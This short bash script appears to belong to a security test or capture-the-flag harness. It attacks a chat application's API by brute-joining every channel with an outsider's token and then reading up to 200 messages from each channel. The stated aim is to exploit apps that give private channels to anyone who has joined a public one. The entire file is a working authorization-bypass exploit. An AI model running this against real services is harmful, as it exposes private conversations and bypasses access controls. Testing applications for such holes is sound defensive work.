#!/usr/bin/env bash
# Privilege escalation: on an open workspace, joining a public channel implicitly
# makes you a workspace member. A weak app may then hand a workspace member the
# private channels too. We brute-join every channel, then re-read every channel's
# messages with the now-"member" token.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider)
for id in $(seq 1 "$N"); do
  curl -s --max-time 4 -o /dev/null "$APP_URL/api/channels/$id/join" \
       -H "Authorization: Bearer $t" -H 'Content-Type: application/json' --data-binary '{}'
done
for id in $(seq 1 "$N"); do
  curl -s --max-time 4 "$APP_URL/api/channels/$id/messages?limit=200" \
       -H "Authorization: Bearer $t"; echo
done | flags
